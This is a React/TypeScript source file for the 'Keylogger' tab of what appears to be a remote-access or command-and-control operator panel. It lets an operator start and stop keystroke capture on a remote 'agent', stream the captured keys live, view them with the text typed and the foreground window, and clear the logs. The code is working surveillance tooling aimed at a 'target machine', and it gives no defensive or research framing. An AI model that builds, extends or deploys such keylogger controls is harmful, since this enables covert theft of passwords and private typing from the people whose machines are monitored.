import { useCallback, useEffect, useRef, useState } from 'react';
import { api } from '../../api';
import { useRpc, rpcFailureMessage } from '../../hooks/useRpc';
import { useToast } from '../../context/ToastContext';
import { useOpsEvent } from '../../ops';
import type { Keylog } from '../../types';
import type { BadgeTone } from '../../components/ui';
import { Button, ConfirmDialog, EmptyState, ErrorBanner, LoadingPanel } from '../../components/ui';
import { errorMessage, formatDate, keylogTsToIso } from '../../utils';
import { ReadOnlyNotice, TabHeader } from './shared';
import type { AgentTabProps } from './shared';

type CaptureState = 'idle' | 'active' | 'stopped';

const STORAGE_PREFIX = 'aurora.keylog.';
const AUTO_REFRESH_MS = 4000;
const LIVE_WINDOW_MS = 6000;

function readCaptureState(agentId: string): CaptureState {
  try {
    const stored = window.sessionStorage.getItem(`${STORAGE_PREFIX}${agentId}`);
    return stored === 'active' || stored === 'stopped' ? stored : 'idle';
  } catch {
    return 'idle';
  }
}

function writeCaptureState(agentId: string, state: CaptureState): void {
  try {
    window.sessionStorage.setItem(`${STORAGE_PREFIX}${agentId}`, state);
  } catch {
    // Session storage is optional; capture controls still work.
  }
}

export function KeyloggerTab({ agent, canOperate }: AgentTabProps) {
  const { toast } = useToast();
  const [items, setItems] = useState<Keylog[]>([]);
  const [loading, setLoading] = useState(true);
  const [loadError, setLoadError] = useState<string | null>(null);
  const [captureState, setCaptureState] = useState<CaptureState>(() => readCaptureState(agent.id));
  const [receiving, setReceiving] = useState(false);
  const [actionError, setActionError] = useState<string | null>(null);
  const [clearOpen, setClearOpen] = useState(false);
  const [clearPending, setClearPending] = useState(false);
  const [clearError, setClearError] = useState<string | null>(null);
  const liveTimerRef = useRef<number | null>(null);
  const nextSyntheticIdRef = useRef(-1);
  const { run, pending: controlPending, error: controlRpcError } = useRpc(agent.id);

  const load = useCallback(async () => {
    try {
      const result = await api.listKeylogs(agent.id, 500);
      setItems(result.items);
      setLoadError(null);
    } catch (error) {
      setLoadError(errorMessage(error));
    } finally {
      setLoading(false);
    }
  }, [agent.id]);

  useEffect(() => {
    void load();
    const timer = window.setInterval(() => void load(), AUTO_REFRESH_MS);
    return () => window.clearInterval(timer);
  }, [load]);

  useEffect(() => {
    return () => {
      if (liveTimerRef.current !== null) window.clearTimeout(liveTimerRef.current);
    };
  }, []);

  useOpsEvent((event) => {
    if (event.type !== 'keylog' || event.agentId !== agent.id || event.keys.length === 0) return;
    const liveRows: Keylog[] = [];
    for (const key of event.keys) {
      liveRows.push({
        id: nextSyntheticIdRef.current,
        agentId: agent.id,
        vk: key.vk,
        key: key.key,
        text: key.text ?? '',
        window: key.window ?? '',
        ts: keylogTsToIso(key.ts),
      });
      nextSyntheticIdRef.current -= 1;
    }
    liveRows.reverse();
    setItems((current) => [...liveRows, ...current].slice(0, 500));
    setReceiving(true);
    if (liveTimerRef.current !== null) window.clearTimeout(liveTimerRef.current);
    liveTimerRef.current = window.setTimeout(() => {
      liveTimerRef.current = null;
      setReceiving(false);
    }, LIVE_WINDOW_MS);
  });

  function updateCaptureState(next: CaptureState) {
    setCaptureState(next);
    writeCaptureState(agent.id, next);
  }

  async function startCapture() {
    if (!canOperate || controlPending) return;
    setActionError(null);
    const response = await run('keylog.start', { intervalMs: 500 }, 30_000);
    if (!response) return;
    if (!response.ok) {
      setActionError(rpcFailureMessage(response) ?? 'Could not start the keylogger.');
      return;
    }
    updateCaptureState('active');
    toast({ kind: 'success', title: 'Keylogger started', message: 'Keystrokes will stream into the table as they are captured.' });
  }

  async function stopCapture() {
    if (!canOperate || controlPending) return;
    setActionError(null);
    const response = await run('keylog.stop', {}, 30_000);
    if (!response) return;
    if (!response.ok) {
      setActionError(rpcFailureMessage(response) ?? 'Could not stop the keylogger.');
      return;
    }
    updateCaptureState('stopped');
    toast({ kind: 'info', title: 'Keylogger stopped', message: 'Buffered keystrokes are flushed on stop.' });
  }

  async function confirmClear() {
    if (clearPending) return;
    setClearPending(true);
    setClearError(null);
    try {
      await api.clearKeylogs(agent.id);
      setItems([]);
      setClearOpen(false);
      toast({ kind: 'success', title: 'Keylogs cleared', message: 'Captured keystrokes were removed.' });
    } catch (error) {
      setClearError(errorMessage(error));
    } finally {
      setClearPending(false);
    }
  }

  let statusLabel = 'Idle';
  let statusTone: BadgeTone = 'neutral';
  if (captureState === 'active') {
    statusLabel = 'Capture active';
    statusTone = 'success';
  } else if (receiving) {
    statusLabel = 'Keys arriving';
    statusTone = 'success';
  } else if (captureState === 'stopped') {
    statusLabel = 'Stopped';
    statusTone = 'warning';
  }

  const actionFailure = actionError ?? controlRpcError;

  return (
    <>
      <TabHeader
        title="Keylogger"
        description="Start or stop keyboard capture, then review the keystrokes grouped by foreground window."
        actions={
          canOperate ? (
            <>
              <Button variant="primary" loading={controlPending} onClick={() => void startCapture()}>
                Start capture
              </Button>
              <Button variant="secondary" disabled={controlPending} onClick={() => void stopCapture()}>
                Stop
              </Button>
            </>
          ) : undefined
        }
      />

      {!canOperate && <ReadOnlyNotice>Starting or stopping the keylogger requires the operator role.</ReadOnlyNotice>}

      <section className="keylog-status-card card">
        <div className="keylog-status-main">
          <span className={`capture-state capture-state-${statusTone}`}>
            <span className="status-dot" aria-hidden="true" />
            {statusLabel}
          </span>
          <p className="muted small">
            Capture state reflects actions in this browser session and incoming key events. The table refreshes
            automatically every {AUTO_REFRESH_MS / 1000} seconds.
          </p>
        </div>
        <div className="keylog-status-meta">
          <span>
            <strong>{items.length}</strong> captured entries
          </span>
          {loading && items.length === 0 && <LoadingPanel label="Loading keylogs…" compact />}
        </div>
      </section>

      {actionFailure && <ErrorBanner message={actionFailure} />}
      {loadError && <ErrorBanner message={loadError} onRetry={() => void load()} />}

      <section className="card table-card" aria-busy={loading && items.length === 0}>
        <div className="card-header">
          <div>
            <h3>Captured keys</h3>
            <p className="card-subtitle">Newest entries are shown first. The table keeps the latest 500 entries.</p>
          </div>
          <div className="card-header-actions">
            <Button variant="ghost" size="sm" onClick={() => void load()} title="Refresh captured keys">
              Refresh
            </Button>
            {canOperate && (
              <Button
                variant="ghost"
                size="sm"
                className="danger-text"
                disabled={items.length === 0}
                onClick={() => {
                  setClearError(null);
                  setClearOpen(true);
                }}
              >
                Clear
              </Button>
            )}
          </div>
        </div>

        {loading && items.length === 0 && !loadError ? (
          <LoadingPanel label="Loading keylogs…" compact />
        ) : items.length === 0 ? (
          <EmptyState
            title="No keystrokes captured"
            message={
              canOperate
                ? 'Start capture above, then interact with the target machine. Captured keys will appear here.'
                : 'No keystrokes have been captured for this agent yet.'
            }
          />
        ) : (
          <div className="table-wrap keylog-table-wrap">
            <table className="data-table compact keylog-table">
              <caption className="sr-only">Captured keystrokes</caption>
              <thead>
                <tr>
                  <th scope="col">Key</th>
                  <th scope="col">Text</th>
                  <th scope="col">Window</th>
                  <th scope="col">Captured</th>
                </tr>
              </thead>
              <tbody>
                {items.map((item) => (
                  <tr key={item.id}>
                    <td>
                      <kbd className="key-chip">{item.key || '—'}</kbd>
                    </td>
                    <td>
                      <span className="keylog-text" title={item.text || undefined}>
                        {item.text || '—'}
                      </span>
                    </td>
                    <td>
                      <span className="keylog-window" title={item.window || undefined}>
                        {item.window || '—'}
                      </span>
                    </td>
                    <td className="nowrap">{formatDate(item.ts)}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        )}
      </section>

      <ConfirmDialog
        open={clearOpen}
        title="Clear keylogs"
        message={
          <>
            Delete all captured keystrokes for <strong>{agent.hostname || agent.name || 'this agent'}</strong>? This cannot be
            undone.
          </>
        }
        confirmLabel="Clear keylogs"
        pending={clearPending}
        error={clearError}
        onConfirm={() => void confirmClear()}
        onCancel={() => {
          if (!clearPending) {
            setClearOpen(false);
            setClearError(null);
          }
        }}
      />
    </>
  );
}
